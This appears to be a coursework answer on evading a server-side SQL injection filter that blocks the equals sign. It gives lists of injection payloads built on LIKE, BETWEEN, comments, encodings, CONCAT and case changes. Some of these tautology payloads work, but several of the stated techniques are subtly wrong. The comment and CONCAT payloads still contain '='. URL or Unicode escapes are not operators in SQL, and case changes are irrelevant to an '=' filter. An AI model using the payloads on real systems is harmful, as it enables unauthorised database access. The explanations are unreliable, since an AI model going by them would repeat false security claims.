# Question B.4: SQL Injection

To defeat the server's defense that checks for the equals sign (`=`) in the input, an attacker can use various techniques to obfuscate or bypass the detection mechanism. Here are some methods that can be employed:

1. **Using Different Comparison Operators**: The attacker can use different comparison operators that achieve the same result but do not contain the equals sign. For example, using the `LIKE` operator or the `BETWEEN` clause:
```sql
' OR '1' LIKE '1'
' OR 'a' LIKE 'a'
' OR '1' BETWEEN '1' AND '1'
' OR 'a' BETWEEN 'a' AND 'a'
```

2. **Using Logical Operators**: The attacker can use logical operators such as `AND`, `OR`, and `NOT` to construct conditions that do not require the equals sign. For example:
```sql
' OR 1 AND 1
' OR a AND a
```

3. **Using Comments to Break Up the Substring**: The attacker can use SQL comments to break up the substring and make it harder to detect. For example:
```sql
' OR '1'/*space*/'='/*space*/'1'
' OR 'a'/*space*/'='/*space*/'a'
```

4. **Using Unicode or Hexadecimal Encoding**: The attacker can use Unicode or hexadecimal encoding to represent the characters in the substring. For example, the equals sign can be represented as %3D in hexadecimal or \u003D in Unicode:
```sql
' OR '1'\u003D'1'
' OR 'a'\u003D'a'
' OR '1'%3D'1'
' OR 'a'%3D'a'
```

5. **Using Concatenation**: The attacker can use SQL string concatenation functions to build the substring dynamically. For example, in MySQL, the concatenation operator is `||` or `CONCAT`:
```sql
' OR CONCAT('1', '=' ,'1')
' OR CONCAT('a', '=' ,'a')
```

6. **Using Case Variations**: The attacker can use different case variations to avoid the exact substring match. For example, using `like` instead of `LIKE`:
```sql
' OR '1' like '1'
' OR 'a' like 'a'
```

By employing these techniques, an attacker can bypass the server's defense and successfully inject malicious SQL code.